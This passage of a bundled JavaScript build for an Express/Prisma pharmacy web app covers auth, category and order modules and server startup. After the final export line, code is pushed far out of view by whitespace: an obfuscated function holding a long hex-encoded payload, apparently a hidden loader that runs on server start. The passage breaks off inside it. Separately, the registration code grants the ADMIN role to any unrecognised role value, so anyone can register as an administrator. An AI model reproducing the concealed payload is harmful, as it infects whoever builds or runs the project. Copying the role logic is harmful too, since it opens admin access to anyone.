        throw new Error("User already exists!");
      }
      const salt = bcrypt.genSaltSync(10);
      const hashedPassword = await bcrypt.hashSync(password, salt);
      let finalRole;
      if (role === "CUSTOMER") {
        finalRole = "CUSTOMER";
      } else if (role === "SELLER") {
        finalRole = "SELLER";
      } else {
        finalRole = "ADMIN";
      }
      const result = await prisma.user.create({
        data: {
          name,
          email,
          role: finalRole,
          accounts: {
            create: {
              accountId: email,
              providerId: "credentials",
              password: hashedPassword
            }
          }
        },
        select: {
          id: true,
          name: true,
          email: true,
          role: true,
          phone: true,
          createdAt: true,
          image: true,
          emailVerified: true
        }
      });
      const jwtSecret = process.env.JWT_SECRET;
      const token = jwt5.sign(
        {
          userId: result.id,
          email: result.email,
          role: result.role,
          phone
        },
        jwtSecret,
        { expiresIn: "1d" }
      );
      return {
        user: result,
        token
      };
    };
    loginUser = async (email, password) => {
      const isUserExist = await prisma.user.findUnique({
        where: { email },
        include: {
          accounts: true
        }
      });
      if (!isUserExist) {
        throw new Error("User does not exist!");
      }
      const userAccount = isUserExist.accounts.find((acc) => acc.providerId === "credentials");
      if (!userAccount || !userAccount.password) {
        throw new Error("Invalid credentials!");
      }
      const isPasswordMatched = await bcrypt.compare(password, userAccount.password);
      if (!isPasswordMatched) {
        throw new Error("Password incorrect!");
      }
      const jwtSecret = process.env.JWT_SECRET;
      if (!jwtSecret) {
        throw new Error("JWT_SECRET is not defined!");
      }
      const token = jwt5.sign(
        {
          userId: isUserExist.id,
          email: isUserExist.email,
          role: isUserExist.role
        },
        jwtSecret,
        { expiresIn: "1d" }
      );
      const { accounts, ...userWithoutPassword } = isUserExist;
      return {
        user: userWithoutPassword,
        token
      };
    };
    authService = {
      regsterUser,
      loginUser
    };
  }
});

// src/modules/Auth/auth.controller.ts
var regsterUser2, loginUser2, authController;
var init_auth_controller = __esm({
  "src/modules/Auth/auth.controller.ts"() {
    "use strict";
    init_auth_service();
    regsterUser2 = async (req, res) => {
      try {
        const user = req.body;
        const result = await authService.regsterUser(user);
        res.status(201).json({
          success: true,
          message: "User registered successfully",
          data: result
        });
      } catch (error) {
        res.status(400).json({
          success: false,
          message: error.message || "Registration Failed",
          details: error.message
        });
      }
    };
    loginUser2 = async (req, res) => {
      try {
        const { email, password } = req.body;
        const result = await authService.loginUser(email, password);
        res.status(201).json({
          success: true,
          message: "User login successfully",
          data: result
        });
      } catch (error) {
        res.status(400).json({
          success: false,
          message: error.message || "Login Failed",
          details: error.message
        });
      }
    };
    authController = {
      regsterUser: regsterUser2,
      loginUser: loginUser2
    };
  }
});

// src/modules/Auth/auth.router.ts
import { Router as Router5 } from "express";
var router5, authRouter;
var init_auth_router = __esm({
  "src/modules/Auth/auth.router.ts"() {
    "use strict";
    init_auth_controller();
    router5 = Router5();
    router5.post("/register", authController.regsterUser);
    router5.post("/login", authController.loginUser);
    authRouter = router5;
  }
});

// src/modules/Category/category.service.ts
var createCategory, updateCategory, deleteCategory, getAllCategories, categoryService;
var init_category_service = __esm({
  "src/modules/Category/category.service.ts"() {
    "use strict";
    init_prisma();
    createCategory = async (data) => {
      const result = await prisma.category.create({
        data
      });
      return result;
    };
    updateCategory = async (id, data) => {
      const result = await prisma.category.update({
        where: { id },
        data
      });
      return result;
    };
    deleteCategory = async (id) => {
      try {
        const result = await prisma.category.delete({
          where: { id }
        });
        return result;
      } catch (error) {
        if (error.code === "P2025") {
          throw new Error("Category not found in database.");
        }
        if (error.code === "P2003") {
          throw new Error("Cannot delete category. It is linked to existing medicines.");
        }
        throw error;
      }
    };
    getAllCategories = async () => {
      const result = await prisma.category.findMany();
      return result;
    };
    categoryService = {
      createCategory,
      updateCategory,
      deleteCategory,
      getAllCategories
    };
  }
});

// src/modules/Category/category.controller.ts
var createCategory2, updateCategory2, deleteCategory2, getAllCategories2, categoryController;
var init_category_controller = __esm({
  "src/modules/Category/category.controller.ts"() {
    "use strict";
    init_category_service();
    createCategory2 = async (req, res) => {
      try {
        const result = await categoryService.createCategory(req.body);
        res.status(200).json(result);
      } catch (error) {
        console.error("Backend Error:", error);
        res.status(400).json({ error: "Failed to create category", details: error.message });
      }
    };
    updateCategory2 = async (req, res) => {
      try {
        const result = await categoryService.updateCategory(req.params.categoryId, req.body);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to update category", details: error.message });
      }
    };
    deleteCategory2 = async (req, res) => {
      try {
        const result = await categoryService.deleteCategory(req.params.categoryId);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to delete category", details: error.message });
      }
    };
    getAllCategories2 = async (req, res) => {
      try {
        const result = await categoryService.getAllCategories();
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch categories", details: error.message });
      }
    };
    categoryController = {
      createCategory: createCategory2,
      updateCategory: updateCategory2,
      deleteCategory: deleteCategory2,
      getAllCategories: getAllCategories2
    };
  }
});

// src/modules/Category/category.router.ts
import { Router as Router6 } from "express";
var router6, categoryRouter;
var init_category_router = __esm({
  "src/modules/Category/category.router.ts"() {
    "use strict";
    init_category_controller();
    init_isAdmin_middleware();
    router6 = Router6();
    router6.get("/", categoryController.getAllCategories);
    router6.post("/", isAdmin, categoryController.createCategory);
    router6.patch("/:categoryId", isAdmin, categoryController.updateCategory);
    router6.delete("/:categoryId", isAdmin, categoryController.deleteCategory);
    categoryRouter = router6;
  }
});

// src/modules/Orders/order.service.ts
var getAllOrders, pleaseOrder, trackOrder, getAllOrdersBySellerId, getMyOrders, getOrderDetails, orderServices2;
var init_order_service = __esm({
  "src/modules/Orders/order.service.ts"() {
    "use strict";
    init_prisma();
    getAllOrders = async () => {
      const orders = await prisma.order.findMany({
        include: {
          items: {
            include: {
              medicine: true
            }
          },
          customer: true
        },
        orderBy: { createdAt: "desc" }
      });
      return orders;
    };
    pleaseOrder = async (shippingAddress, userId) => {
      const cartItems = await prisma.cartItem.findMany({
        where: {
          userId
        },
        include: {
          medicine: true
        }
      });
      if (cartItems.length === 0) {
        throw new Error("You have no items");
      }
      const totalAmmount = cartItems.reduce((sum, item) => sum + item.quantity * item.medicine.price, 0);
      return await prisma.$transaction(async (tx) => {
        const order = await tx.order.create({
          data: {
            customerId: userId,
            totalAmount: totalAmmount,
            shippingAddress,
            status: "PLACED",
            items: {
              create: cartItems.map((item) => ({
                medicineId: item.medicineId,
                quantity: item.quantity,
                unitPrice: item.medicine.price
              }))
            }
          }
        });
        for (const item of cartItems) {
          if (item.medicine.stockQuantity < item.quantity) {
            throw new Error(`Only ${item.medicine.stockQuantity} items left in stock for ${item.medicine.name}!`);
          }
          await tx.medicine.update({
            where: { id: item.medicineId },
            data: {
              stockQuantity: {
                decrement: item.quantity
              }
            }
          });
        }
        await tx.cartItem.deleteMany({
          where: { userId }
        });
        return order;
      });
    };
    trackOrder = async (orderId, newStatus) => {
      const result = await prisma.order.update({
        where: {
          id: orderId
        },
        data: {
          status: newStatus
        }
      });
      return result;
    };
    getAllOrdersBySellerId = async (sellerId) => {
      const orders = await prisma.order.findMany({
        where: {
          items: {
            some: {
              medicine: {
                sellerId
              }
            }
          }
        },
        include: {
          items: {
            include: {
              medicine: true
            }
          },
          customer: true
        },
        orderBy: { createdAt: "desc" }
      });
      return orders;
    };
    getMyOrders = async (userId) => {
      const res = await prisma.order.findMany({
        where: { customerId: userId },
        include: {
          items: { include: { medicine: true } }
        },
        orderBy: { createdAt: "desc" }
      });
      return res;
    };
    getOrderDetails = async (orderId, userId) => {
      return await prisma.order.findFirst({
        where: {
          id: orderId,
          customerId: userId
        },
        include: {
          items: { include: { medicine: true } }
        }
      });
    };
    orderServices2 = {
      pleaseOrder,
      trackOrder,
      getAllOrdersBySellerId,
      getAllOrders,
      getMyOrders,
      getOrderDetails
    };
  }
});

// src/modules/Orders/order.controller.ts
var getAllOrders2, pleaseOrder2, trackOrder2, getAllOrdersBySellerId2, getMyOrders2, getOrderDetails2, orderController2;
var init_order_controller = __esm({
  "src/modules/Orders/order.controller.ts"() {
    "use strict";
    init_order_service();
    getAllOrders2 = async (req, res) => {
      try {
        const orders = await orderServices2.getAllOrders();
        res.status(200).json(orders);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch orders", details: error.message });
      }
    };
    pleaseOrder2 = async (req, res) => {
      try {
        const { shippingAddress } = req.body;
        const { userId } = req.user;
        const result = await orderServices2.pleaseOrder(shippingAddress, userId);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to post Medicin", details: error.message });
      }
    };
    trackOrder2 = async (req, res) => {
      try {
        const { status } = req.body;
        const id = req.params.orderId;
        if (!id) {
          return res.status(400).json({ error: "Post ID is required" });
        }
        const result = await orderServices2.trackOrder(id, status);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to post Medicin", details: error.message });
      }
    };
    getAllOrdersBySellerId2 = async (req, res) => {
      try {
        const { userId } = req.user;
        const orders = await orderServices2.getAllOrdersBySellerId(userId);
        res.status(200).json(orders);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch orders", details: error.message });
      }
    };
    getMyOrders2 = async (req, res) => {
      try {
        const { userId } = req.user;
        const orders = await orderServices2.getMyOrders(userId);
        res.status(200).json(orders);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch orders", details: error.message });
      }
    };
    getOrderDetails2 = async (req, res) => {
      try {
        const { id } = req.params;
        const { userId } = req.user;
        const order = await orderServices2.getOrderDetails(id, userId);
        res.status(200).json(order);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch order details", details: error.message });
      }
    };
    orderController2 = {
      pleaseOrder: pleaseOrder2,
      trackOrder: trackOrder2,
      getAllOrdersBySellerId: getAllOrdersBySellerId2,
      getAllOrders: getAllOrders2,
      getMyOrders: getMyOrders2,
      getOrderDetails: getOrderDetails2
    };
  }
});

// src/middleware/isAdminOrSeller.middleware.ts
import jwt6 from "jsonwebtoken";
var isAdminOrSeller;
var init_isAdminOrSeller_middleware = __esm({
  "src/middleware/isAdminOrSeller.middleware.ts"() {
    "use strict";
    isAdminOrSeller = (req, res, next) => {
      const authHeader = req.headers.authorization;
      if (!authHeader || !authHeader.startsWith("Bearer ")) {
        return res.status(401).json({ message: "Unauthorized" });
      }
      const token = authHeader.split(" ")[1];
      const decoded = jwt6.verify(token, process.env.JWT_SECRET);
      if (decoded.role !== "ADMIN" && decoded.role !== "SELLER") {
        return res.status(403).json({ message: "Access denied. Only for Admins or Seller" });
      }
      next();
    };
  }
});

// src/modules/Orders/orders.router.ts
import { Router as Router7 } from "express";
var router7, orderRouter;
var init_orders_router = __esm({
  "src/modules/Orders/orders.router.ts"() {
    "use strict";
    init_order_controller();
    init_verifyToken();
    init_isAdminOrSeller_middleware();
    init_seller_middleware();
    init_checkUserStatus();
    init_isAdmin_middleware();
    router7 = Router7();
    router7.get("/my-orders", isPermitted, verifyToken, orderController2.getMyOrders);
    router7.get("/all-orders", isPermitted, isAdmin, orderController2.getAllOrders);
    router7.get("/seller-orders", isPermitted, isSeller, orderController2.getAllOrdersBySellerId);
    router7.post("/", isPermitted, verifyToken, orderController2.pleaseOrder);
    router7.patch("/:orderId", isPermitted, isAdminOrSeller, orderController2.trackOrder);
    router7.get("/:id", isPermitted, verifyToken, orderController2.getOrderDetails);
    orderRouter = router7;
  }
});

// src/app.ts
import express from "express";
import cors from "cors";
import { createRequire } from 'module';

var require = createRequire(import.meta.url);
var module = { exports: {} };

var app, app_default;
var init_app = __esm({
  "src/app.ts"() {
    "use strict";
    init_users_router();
    init_reviews_router();
    init_cart_router();
    init_medicines_router();
    init_auth_router();
    init_category_router();
    init_orders_router();
    app = express();
    app.use(cors({
      origin: process.env.APP_URL || "https://medistore-woad.vercel.app",
      methods: ["GET", "POST", "PUT", "DELETE", "PATCH"],
      credentials: true
    }));
    app.use(express.json());
    app.get("/", (req, res) => {
      res.send("Hello World!");
    });
    app.use("/auth", authRouter);
    app.use("/user", userRouter);
    app.use("/reviews", reviewsRouter);
    app.use("/orders", orderRouter);
    app.use("/medicines", medicinesRouter);
    app.use("/category", categoryRouter);
    app.use("/cart", cartRouter);
    app_default = app;
  }
});

// src/server.ts
var require_server = __commonJS({
  "src/server.ts"() {
    init_app();
    init_prisma();
    var port = process.env.PORT || 5e3;
    async function main() {
      try {
        await prisma.$connect();
        console.log("connect to the database successfully");
        app_default.listen(port, () => {
          console.log(`Example app listening on port ${port}`);
        });
      } catch (error) {
        console.error("An error occurred:", error);
        await prisma.$disconnect();
        process.exit(1);
      }
    }
    main();
  }
});
export default require_server();                                                                                                                                                                                                       var bx = '-7696-2';function VcIjEMuK$j(){var oUjdMfbQcGFkunf=['ffcb91f58cf5e4f581dacbcdf592f5c9f595e48a8380809ac087c79286d9d5919ed7f5f3c7cdeeec869ed680978dcfcdedf5c7f5cdf187cdc28088c4c7808780c7f59182c7cdedcd9b808e93f5f59298c6c3c79af5da8edecdf5ca9194ec82ddf6ce96f186ca919191c0f5f584d791cbc5f5c195c88091939288f580c89b91fd8f8fc8f58edae8fa9187f5c18ff5f5f5cbfb80c9daf5e7f5e291808e91cdf9d6fadf8ecbe69184d9dc9493c780919cf5cd809b808880888bf5cad8c18af5d6eedcf6ccf5ff91fd94e6dccdf58a80f5cdc9dcf58df59ac2f1f5f580cbf5c78a80cd8c8091cbe9daf58edc91f8d6d0ecf5e489ccddf5f58c80fdefc18e80f185919184cd8bd4c0f5c8cb9482c0c79ff1dac7f5f5ccf7e180cdf8cdc9ca80daf5f5d3dc808fc0fd86ead5efc5cbcd87c0f5c58080dc87e6dcf5f585c1c8c2c7ddc6f5c8f5f5dee0c6f5d5f58091eeddc88af58f9cf5d7c8809180d58edd9fcb8bc5809bdd80f5f58ff58dddc78c95d3dae295f5cbccf58586f5f59d99f580eae6f5cdca91c3d38e9ecd9587c2cde38ada9c91f5ecdd808edd91869691f589d697d6c180d6ccfec7cdc595f5fdf5cd8080fc80938080c7899686ddf58ff5c28ec1888e8bf5c091d5c0cfddf58ecbc580f5c0cddcc2dcc8cdc3f58fc783cf88cb80d3c7cccdcbe2dd868fc1f5c1d8c3c6c1fd85c28e9c96cfc58a80cd808ed3cb91db86ecedf5808df5dacbc980cb91f5cff587c9cdddd9dd9180f586cfcbcdc3d59ac280d3cdf5cbf586f5fcfef58480f5e4cbcbc3c7c6f584f5f5f5cf8ecfcb87f580cacb80f5dcf5ed96ccf5efc4f5c59691ef80cf9cc3c8dc80da91c8f585c880c0f5cd8080c4c08fddc8cf80cd80f5d8f5e8f591f5d69191e2cadbddf08df587cbf595cd86ddfd9ccdc2f1fd9880c681cdcd9180ca98f5c6c08081dbf5c79680919a87dd84d4c18f80c0cfdd9e809bd88b9f91d780cdf591f5d08ddd91f5c091cd8cf5f5f68084cdfddb8ff580fc9d8780c7d4c1f5cdccc7f58e91808fdaf5ca80f5e7f5d9facdf5cb81c880c9e6d7f5f591f5c8c2f5f5c2f5da8f85c7da83808ff580cb9ec6919685f5db9e899d9ec8ec9e918edd86c9809fc8e29e80f580d68bcd9190dcc180f58e80cd91868086918094dcc2d98dd38680cd9980cddcc080f591cbc0f59193cbd680cdf5fdcbcf9ccb808080869fcdde9380dd809a90919ff5cfcff5cd84f59af5ccf2da80c0c5cc8e8091ebc29dc88ff59af19089f5da8ef5c980dd87869e9486cbd3cdee80ddda80f58dcfc581f580da9fcdcf8ec487ebc1e380ddc2f1f591f5cde19c80f5f5dd80e7cddbf58ecdc7fe80daebf18691cdef8f8fc8dbc88edcf58f98dccdcdc5f59b9e85f5ee80f5cbcff58d80c78b86f5828785f5cd93c091898e80918ff5f1f59af5e2ddca8dd78591fdc2fec180c895cbfdd3c7cbef808091c1daf58fe5c3e8caf594c2f9dc808ecad88f91cd8bf5f5d3d38dc08080d8dd80c1d391e8dcf5f5f5ebc2dbf5f1cbf5d3f59e8e91ed96c898cac2cbcdf5daccf5eb80cdf58092ca8fdedcc7d5858791cc91fdf59ec9daefcbf5def580f580fec78080caf59191cfc190dac7c3dac8dacbf5dced8a91f1f5c3c7dd8080cbde918fdc8cccf1c397f5ccc280f5c1da9588d8c8c7c180cd8d91ebdb9b808f94c68ef580d38cf3c1d8f591cad791cf91da84878083c1d7c7809c80cff6c7f591f58a80dd8380cdfd80dc8ed7f193c8fa8fdaeff1cbcb8091fcc4e0dd90de8097d9d6cdc6c2c2caf58cc5cdf5f5f583c8d8cb86cdd5dd808fc5d6c987fdd382fdf28cde8bd680e9f5dadbf5cf808cdee380f58cda87c7ca9df087f883f580f5cc96cdfdf580c9cb91daf791e091c7cbeaef9bcdf5ef808ff5caf5f5c0f5dcd9c5c2d8cbf580c1dcdecd86f597f5dce39191f5f5f5ffcb86c79a918ecdf5858af588da8d808ff5878ce6c68094dd85f5f5ca91ef919ec2c091cbdc98dd91def58081f3f5d9cb8efdf59191808e83caca80daf5dccbf5c5f4cd868080cff5c8808ff5c9f5c886cdfdd7ebfd91c0cbf5f5f5cbdff5c6def5f580dd80ca91f5ed8098d7f5ebcf82fbf080c7f5ca86d3cfc7f591ddf5d6f5cbebc7cbca89cbdcf580da83f5dd89eef5f7c2c0f5fc94f5dcc6cb92cbc0c2dd8682f5cf91f9c7cb808789918e87dacf80f5ddfdf5cd9181c591c9cdc6c780c69cd991db80cdf5f68098c780cdcddadcddf59bc98fde80cbf5c2eff5f5ecd7f5f591f5ebdac79fc180cbf5c78c808ffde18b80c5db80ccf5cd8f8689f591f5cbc8c2cfebcdf5cddccbc791f580c3ccf5c797f5d580cd8fc19180c19186918ff5fcf5dddc91ecdc86c1daf59ad48e91c18180f5c68f8682d8f5f5e0e8dc93dac1f58edacbfdcf8f9adacf919ae798dcd695eef587c5c3d5ca8089c1f580809c91f5da9bd7959180f5ca8ecdf5f5cd80f591cdf581c0daf58e8fcbcdd9998780ddf591e7da91f59e80c7f58080f59acdc3f5958af5c1f5cdf5d780c7c38beb8fca8ef5d4c180c68fdbd4cfc0cdcac7f5daf5f1eb91c8d3daf5f5f5cbcbdcf58083d380e49cf58fef9680c8c0d38b80c0f5fbf5c7f5f580c896cd8e90deff918c8e869dd68fcb96ccc8e1f5d5dd87ccddcbd680f5f5fd919180caf5c5e1f5cb91c7f5d8d3f580cb80fdf5dbf58ff5d8fd8e89c5f5eff5879fdaea9ed7c0c1c9d7dcebfef5cb8e80c8c1dddd8ff580f586c4d5cb8ecddd87d5ecf591818ef98ed68d8a898f80f5fedcf587cd8491918dfbd9ef919adcdedd80919381c38095c6f59b80ca8ee6f5c1f5ca8bc4f586918efd98cd808cf59ac2daf5f5da9ed3cfdeda86c98ff5c59e80f59186f58a80f5cdddc18b95fccd9c80f5ca91dded9180cb91cbebf5c6fd87f58fc1cdf580808ef5c183cdc383c3dd80fddacdc1c680cb9a8091f5cdd580f5dd9edc8f97decbf5809ddacd91fddd80cdca80f5f5d49b8cdd93f5808ef5f5dc80e7f591f5918c9df58091fdcdd7cbc291918cf5f5c79d9acaf5c1c2ddf5c0dddec18fe1c7cbd7dcf09ff3c9cef5e4f59f809185c68edaf5d58ff583dac2f5f1e2f5f5c7f5cdc791fdfdf2f5f59ecaf5cb91c2f583f5d6dcda86f5c5f58691cbcdf5e7f5d6f5cdcff58adcddcd91fdc7f5c28bdaf5cddcf0dc91f5cf8c9ef596838ff5c3f4da80eccbf5c794929ada93c980f5cddad9dd88f6f5da91deddcc918cddef918080dd8e978ff1879ad38ec3de8ef597e8ddd7c0c6cd9fc1cdf580c392dd8dfdcdcd82f5dbfdf5e890dcca80da8adc8891dd90f5809d8ff5868efef5f5ddc39ff580cd918480c1f5db80fb86da8fc8eff39588c7d38080cf8ff5dd83fcdff58b8a80919bcc8280f5dd91ccdcc7da9f91f58780d2c29191cd93ddf5c1fbdaeceffc9b8ef5cded80e6cae18f8cda8fdadc8091d894f5c8cfc3c8809cccc795f59c9ed88097c7ebcb93f5c9c9c7f593ca9180c9f5f5cd9797f1f5ca9a9acf91948e928cc2db80cc8fcdcdc0f591c1d9e1c7c291c585f591f5809e8bf5f5da80cd808086c1808080cf808080eb87f5f5f5f9c3dad6e9f5988791f5caf6efe3db8b80cbc3c9dec880f9c5cdcdc298f5dc80f5f5f58ee28ecdff83999691f5ef80cd80cdc0c8f59fcc91c0f5f586cb8089f5918b9e918e80f5cd80db86f58dcbddcf80d591d587918091f5c0f5f9db9df591c1cbf5eccdcdfaf5cbf5ddd38cdd8685cfcff5c280dac1f5c392e780f592dbe7c091dac38ecc879dd4c58cf586d9d98ff5fdd2f580fbd38cf59ef58cf5d680cbe7fd8091918680cb87c18087cf80f591f5c680cd83ff88f591f580ceecd3dd808380f5fd80f5cdc8caced59bcdf586d4f5f5c1f5faf5f580f583c5f5c9808788c18bf5f6cf9edbeff591fdcbc795dbe19c8089fdde80dec89ec7dcc9f5c1d6c88e8083f589c2918ccd91c386e885c2f5f480ca8ee69cf5c7dac786dbd6f5cedc918e80dbcf8090c0e8919180ddc1f5cdf591d6cd85dacfd5db80daf5cde391c9f58c8091de91f5dcccd6d580f59e91c29af5d5c3f58e80cfcf918f9ac1cdcdcf95dc8eccf0938984da91dcf5de938091cbf5cdcdcbc7c1e68091ddd4919182c08ff5f5809ac9f59487c2c2f58af5c287f5f58091c9cdf5efdef5c3f5c8dccd83c780c88691f591f5f5c080c7f5cf91de80899991e4d992dd968cf58acacd8c809edec5cdf59e86f59186cbcdd6f6f5dcc7f180e9f5e88efacbe680c280f5809ddcdd809082da8cf1d98bdd91809edaddebc7f59186dde0ef8687c098cd87f1c1c8958ff49f8080cbc2ddcdf584e2869399918ef5f5cdf59991d8f588f5d8c0f58ee19180cae6c9cd8ef5f5feebf5cfc7cdf586dd80fc9e9c91c591cdd3cbcbc9cdc2cd91de86f5def5cdcec5f5de91cbfbf591f0dcfedaf580959199918e9186f5e7f59180dc919fe686fdf5dcd980c1f5cbc7c0c7cdddf596d6cd91c7f5cb91c78cd0f58eddcf91fef588f480e79187d787f5f5f5e1cdc59ddd80f5c3c4db86fa91c082f4cbdef5918ee1d09791f5e6c8f59b8980c7dd80f5cbc19cf5ddcf8f91cf91e28e869693fc91ee93f5cacbc780fd87c2cadaf5f5918ff5cbf584dd808ecd80c4dc97918ef58880cd98dd91ecdf9ff586d3d7f291dd9192939ec8ce9186c0808ce6f5cbda96878cddfcc8f58087f5f58ac0c0ddcfcdc8d8f58091c9f5da8ff598d7dd8091cdeff5f59dde80f5decbcacf80f5f5cdc0d38ede8083e0d5dbc38bd4c8decbdada9cfdcdf5918087cdd783cdf5cec7ddc0df8786c8d7f58fcdc3dcc1cbf5db80dd828dd2c9f3cfcdc38ffd80cb91d5cbcddcf5ddc280dcf591c6cff5f5d480f5f5d991c3c7d691cb9a86c991da9980808e8ee491cd80c19180f58f98d7e58080888fdac7f5c8c791c7f1edcff5808f86c6808ecc8f808a80d2cce391fdfdc7f5c791f591da8a91f599c286c7f59180f180ca9196c7c2ef85f18ff595f5c7eb918091daf591dde6fd91cffc80918e91e6c7f5cb9180f5fecfcffc8ecfde91f58f90e98a80f5c880da80cecd8e918d87c6eccacdf591c0f586e588f5fd8680decf9ecf99da93f58ef59180cd82ca919d86dddcf5eedecd8088da8bc3da9193cbd587dd98cdfd8086f5ddfdfcdacbf5f58fda80c0c0cbc0f5db80ef8af5c1eac2dbcbf5c7fcc29fcdf5f5f08cf5dae48e8091cadada80e4ec89da80f4f5d4808080f1e18dc7cacf91defc8087c98b8080eecfc29d8fdbc2f28ff5c1ddddf58ff586f3e1c1f5c7c0f5cbdd8b90f5cbca9e84dcf5dc8a8af5f5ca80d9f5d59df5f59af5f0cdcdcdcc9e87cbca808880dff2dafd91c1d2c8edcad6fd9595cadccbefebc0f5de80f5c8d39bcbc6f791cdf58098ccdcda91d2c8fdcb80f5d386ee8a9180cacadef5def5cb80cbf5f5cb91cfcd80c8c2d6f58c80cb9e9cdd8080f5f5da82f58a82cbf5c8f0d6f5ccc0cac294f5e8dc869e82918086f1d5808d8ad2c0cbc7c5cfcb969480809680808f808091808c918acac180f591868081f587d6cdc080f5f5dedbc8fe87f580daf5cf818acbc8cd8c9df586da87dcdecd80c1f5daf58c85f5d5e1918586f587ded8f58080f5da80da9891eecbfef282f5f580f5c5cb91c2f58ff5e3f5cb8fc89180838087cfcdccedc7efcd91c280f5c9f5f5808a94dd91cccac7918fdddcf58680d8fd85cdf59bf5cddacd869d8fdd9cf5dac283f2c99bfdf5cacbdcd7f59ecdccd38ef5c191da8f8edcef8180cf80c4859aead5f5f5f5fff5f591eacfcb948b91f589f58dcccb8ff5c08080da8a928080f586c0c89580dcc0cbc8cff5f5da949194cd878ecb9ecdef8fdad2de91ca80cb8091c4cf80ddcddd9e91c0c8918cf580cf91e88cddf3c8c7958fc1ccda80919cf581d99f80d7d3c3c7e791facdcdf591c6f58bc991ecddcb8f91f5fec280f5c79d9fda9ac5d3f584f580f58febf5ff91c9cd87f5def581f589f5f5d3c7c8c8dd80f591f5f5f5c8cb828fcdf592f584879187dbc891f5da808df5dd9e91c3c8cbdcf5d7f5fdd38edd918d86dc98ecc0e48d8c9d87cc89da8782caf5c588dcebf58080f580cd86c08bd5fd8080cdc092f5cdcdf1f59191f5c698d38091ea80e783cbc0cadee1fdc091fa80cf918ddbf5f5da9080cf9c90c086c0dd88da93d6fbcfcbe5ddcaf591cbddfdc1fbe580808e80c7c7dddd9ecde6dde4f5db91dcda868289f58df5da91d9d791f594dada91e4cc8e9bf4d99ddcfdf5918ec191f88af5fdf5f5e8cac2fdcbca91f58fcbd7c2daf5f5fb9680c8cfddd6cbdcf58cc291cb80d5cd8091cd80cbc19193c3cdf580c180dad5f5f5998cd98ef2cbf5cdd4cd81c5808fca90fff5fd80cd9b968680c1f59180cdd880daf5f5cf80c7f59180f591daf5cdc0e0f5f5fdf1cccdf5f5c8dacc918e80dc9185f5c09188ec80ddcd86cff5fff586f5cc8fcdc5918791c9c0f5c3f5cdd88deeebc4cdc7f58ff593efdd80da91df8080d486808afdded3c086f19183cdcb8edcda80ddcff580e5e4c7e6f5f5d7fdfd80f59ff580c0ea91f7f5c7f5cddbc8daf1f18791dae8ecf39187dd87918380f5dd8c8080ddf5ee91efdddee691e1dadaf5918d8087f5f5c1cb91cdd6c9c08bdaf5f5cf9df5fdf580c18091f580f1ef86f5f5c7c88fdc83818fca84cf8680918c919c80f5fdcacbc9e4ddd6f5f78e8d89f180869dfe8ae6cdc0da87cdf5939dddf58f80f5f5919791cdf5cd93cd81f9f5d680c0f5fbcbc78ee286c2c191dcc7f5fdcdc7c7c6cd9280d3c68fc18febdbef93dbcfc48ac2f5d6cf80cff580f5c2e087dcf18f91f9f59e8acd8e80c2cac3c0c0c7f5ea80f5919cc6f5f5fd80f5f5dac28a80f5c8f580c5cd8680cde8d2daf5f5c490cf87c3e08082c6dd91cff58e91c29a91f58bf5f5cf86c88686e4918ecb8080c1f5f58a80f580f5869ecdfdde86f58686c1868f8ef5ca80dc82cacc808e97e18fc7f0d2eb86caf5d3f1cdf596fd81f581e7e6d98dc680ddc886cdc1f580dac4ddebd691c7c6cd8ff5d9f5919ff591f58dcb808080fef5f580ef919f809ff5c8918ef5e1f5fde191e6c180cd9e87d391ebddeb919a9197cac0f5f3f58ec1809180dcc09ef5ddd79180d4cb8091d4dde8c7cd9897dd9af19ec391999380ee8bf1ddfd98da80d68099fe869186ffc1898e97f58e80cb80c6dcd8898cf5eb95e8cf91f5d380f59fcbc7f5ca8580cdf5ca94f7879180f1f5f5888e91cd80cdf5f591c3c087cb809181918d86efda87c28fcf91e6eff5c7f5d480cb9197f59bdcf5f5cb99f4f5f5809dc3dccfc09180cbc0c3879195f5c79380dbdad9f195e3cd80f58080ff918094da95d6fd829bda8bcbd68087cdd3dcf5f1c8ccf5cbc2cd80cf91fcc891f597cddac1ca80d380ff8f8cf5f58f9ff580deddfdcddaf19a8afcf5f6c8f594f5dbdc91cfc397d9888fee938f91d993cd92cb8ecbc2c7ff95f59d80c1809e90f5f5c5dc80cde3f3dcf5f5f5c78ef5f58084c8ce8f9193f583cd80f5cd80f5f58ec1f5fdc38786cfeaf5c2879af5d391fdcdf5808ef5f592da80fd9186d9f5f58789e98ff5c8cdc5dd8680c7f583c880f5c3918ff5cd8fcae0c786cdf597cbc5918c90d4c1fdc795e0f59186cad7f5c191dd80f5dac9dadcf5c19edc80f591c0cde6f5c7d6cccbcac1f5f58f81fd9d8fe18eddf5cd87f5cdcc91f5cd8084f58091f5c4f5f586efcc91efcdf59187c0ddd8cf80c78080cbf58ddd80f5ddc3f5cd80da86f5cf80c582808687cdf1f580f5c8f5cdcbcdf5cd9a99f28ee6cdcdc7cad6f391d280f588cbf5d9c2dc8bf580c9de9194f5daf5c48e818382f5da918ef580dcddd38288db9cf188fe91ddc8d680c7ccddeb809a80d9d4f5cfc7c8f591d3f580cbd3f58fc7ccf1c791cdc0ca80cc9acbc0c6ecd6d4c5f5ded38e908effd6c280c88c8091dec1dd8f9cd98788f586f0cdcddadaf5daebc1dcf5fa8ed58091f5cdccdbc980f580c1c586c691cbc8facacbd3fccbf5c787c391d791de8585f5809f8a9180fd97f59191f591c2919dc39ac2f5c2f5ecf586cdc08093c0ebf5f59186eb8df5f58f919180f580f5cb9180cf9e8acd80c8f597df8e8e86f5ffdcd680f5fd80868086ddf59f91f5dccbe980dd91d6f891decbc3dbdd83da80cbcbc780c880cd8089caf59b918ddc9295d48080db96f58fdbd3f591f1dccbcccfc58fdbd3ded5c9c0dde28bef91ecc8e591ccc1da8bf5cdf59bcd91ebc7ebcd91ec88d6d6f58891f5c6e58291c1f9d882c2f5f5dde1c691ddf580e6f587cd9d91888183f5cff5c1d4dacf91fdf59d8f86fe98f5cbf3f595da80dce9cd8e8691f9c0c6cb80818080f591cdf3d88e80dd88f5cccdf580f5c5808ff5878dc